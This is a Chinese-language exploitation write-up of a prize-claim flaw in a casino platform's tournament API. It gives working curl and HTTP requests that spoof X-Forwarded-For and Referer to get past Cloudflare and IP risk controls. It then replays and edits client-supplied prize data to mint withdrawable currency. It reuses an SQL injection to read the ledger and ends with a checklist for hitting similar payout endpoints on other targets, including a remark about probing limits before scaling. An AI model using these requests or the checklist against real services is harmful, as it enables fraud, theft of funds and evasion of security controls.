# havanafortuna POST /api/v1/tournament/tournament-claim —— 客户端奖品数据直接入账（无限铸 RSC）

## 1. 漏洞本质

后端逻辑伪代码如下（据请求/响应与账本回读还原）：

```
claim(body, user):
    t = db.tournament.findOne(body.tournamentPrizeData.tournamentId)
    if not t: raise 400 TournamentNotExist(3182)          # 唯一校验
    # 缺失：参赛记录校验、中奖状态校验、rank 校验、幂等键、金额/币种白名单
    for c in body.tournamentPrizeData.coinData:            # 完全来自客户端
        wallet[user][c.currencyCode].balance += c.amount
    tx.more_details = {before, after, isClaimed:true, tournamentPrizeData: body.tournamentPrizeData}
    return 200 {"data":{"message":"Prize claimed successfully"},"errors":[]}
```

三个独立缺陷叠加，任一单用即可铸币：

| 缺陷 | 判据 |
|---|---|
| `coinData[].currencyCode` 客户端可控 | 提交 RSC 即入 RSC（可提现币种） |
| `coinData[].amount` 客户端可控 | 改 50 → 余额 +50 |
| 无幂等 / 无参赛校验 | 同一 payload 无限重放；未参赛的赛事 id 也发钱 |

## 2. 前置条件

- 任一登录玩家的 `accessToken`（注册响应 `data.accessToken` 即下发；无需 KYC、无需充值、无需邮箱验证）。
- 过 Cloudflare：浏览器 UA + `Origin`/`Referer: https://<主域>/`（第三方 Referer 会被 403 拦截页）。
- 登录/注册侧有 IP 风控：`X-Forwarded-For` 给干净美国住宅 IP（如 73.162.55.55），否则 403 `USER_STATE_BLOCKED`。
- 一个真实存在的 `tournamentId`（实测 10、11 有效）。
- 请求直连：`curl --noproxy '*'`（走平台代理可能落到不同边缘）。

## 3. 完整复现序列（实测记录）

### 3.1 登录取 JWT

```bash
curl -sk --noproxy '*' -X POST 'https://api.<主域>/api/v1/user/login' \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://<主域>' -H 'Referer: https://<主域>/' \
  -H 'X-Forwarded-For: 73.162.55.55' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  -d '{"username":"<自建号>","password":"<REDACTED>"}'
```

响应：`200`，`data.accessToken=eyJ...`；`userWallet` 中 RSC 初始 0.00。

### 3.2 钱包基线（前后对比用）

```bash
curl -sk --noproxy '*' 'https://api.<主域>/api/v1/user' \
  -H "Authorization: Bearer $TOKEN" -H 'X-Forwarded-For: 73.162.55.55'
```

实测回显（节选）：`[{"balance":"2.90","currencyCode":"PSC"},{"balance":"3.00","currencyCode":"BSC"},{"balance":"50344.00","currencyCode":"GC"},{"balance":"2.00","currencyCode":"RSC"}]`

### 3.3 领取（第一次）

```http
POST /api/v1/tournament/tournament-claim HTTP/1.1
Host: api.<主域>
Authorization: Bearer <JWT>
Content-Type: application/json

{"tournamentPrizeData":{"userId":21406,"sc":2,"gc":17,"coinData":[{"amount":2,"currencyCode":"RSC"},{"amount":17,"currencyCode":"GC"}],"rank":1,"tournamentId":11}}
```

→ `200 {"data":{"message":"Prize claimed successfully"},"errors":[]}`
→ 回读钱包：RSC 2.00→4.00，GC 50344.00→50361.00

### 3.4 重复领取（无幂等）

同一 body 原样再提交一次 → 一样 200，RSC 4.00→6.00、GC 再 +17。
（本轮只做到这里就停手，仅小额验证，未做规模化批量刷取。）

### 3.5 金额完全由客户端决定

```json
{"tournamentPrizeData":{"userId":21406,"sc":50,"gc":0,"coinData":[{"amount":50,"currencyCode":"RSC"}],"rank":1,"tournamentId":11}}
```

→ 200，RSC 6.00→56.00。

### 3.6 不校验参赛记录 / 中奖状态 / 排名

该账号在 `tournament_participants` 仅有 t11 一行，且 `prize_won=NULL, prize_coin_type=NULL, rank=NULL, is_winner=false`；对 `tournamentId=10`（无任何参赛记录）提交：

```json
{"tournamentPrizeData":{"userId":21406,"sc":1,"gc":0,"coinData":[{"amount":1,"currencyCode":"RSC"}],"rank":1,"tournamentId":10}}
```

→ 200，RSC 56.00→57.00。

### 3.7 数据库账本取证（证明不是前端假象）

不新增任何注入面，复用既有只读通道（同库 `id=850`：dashboard `DownloadReportJob` 的 `orderBy` error-based SQLi）
执行：

```sql
select more_details::text from transactions where transaction_id=<新tx>;
```

实测三笔：

```
tx 154543: {"before":{"rsc":"0.00"},"after":{"rsc":2},"isClaimed":true,
            "tournamentPrizeData":{... "coinData":[{"amount":2,"currencyCode":"RSC"},...] ...}}
tx 154546: {"before":{"rsc":"6.00"},"after":{"rsc":56},"isClaimed":true,"tournamentPrizeData":{...amount:50...}}
tx 154547: {"before":{"rsc":"56.00"},"after":{"rsc":57},"isClaimed":true,"tournamentPrizeData":{...amount:1...}}
```

`wallets` 回读 `RSC|57.00`。→ 账本、钱包、流水三方一致，非法铸币已实际落库。

## 4. 边界与负结果

- 不带 `Authorization` 同请求 → `401 InvalidToken(3025)`：需要**任意一个登录玩家**，但不需要特权/参赛。
- `tournamentId=999999` → `400 TournamentNotExist(3182)`：这是接口唯一的业务校验，存在即通过。
- 未测：单笔/日累计上限是否存在（本轮只做到 57 RSC 小额），也未见任何风控阈值触发；规模化前应另做速率与上限探测。
- 未做：实际提现出金（RSC 提现仍需 KYC/地址等流程，属资金面下一段）。

## 5. 同类目标复用要点

凡是「领奖 / 结算 / 返佣」接口，按此顺序四个问题各打一次：

1. 币种字段能否改成可提现币种？（`currencyCode` / `coinType` / `asset`）
2. 金额字段是否服务端按赛事配置回查？（改大 / 改小数）
3. 是否有幂等键或 `isClaimed` 前置校验？（原样重放两次）
4. 是否有参赛/中奖/排名前置条件？（换一个自己从未参与的赛事 id）

四问只要有一个"服务端采信客户端"，就是资金面写原语。判据必须以钱包回读 + 账本 `before/after` 为准，不要以接口返回 200 为准。
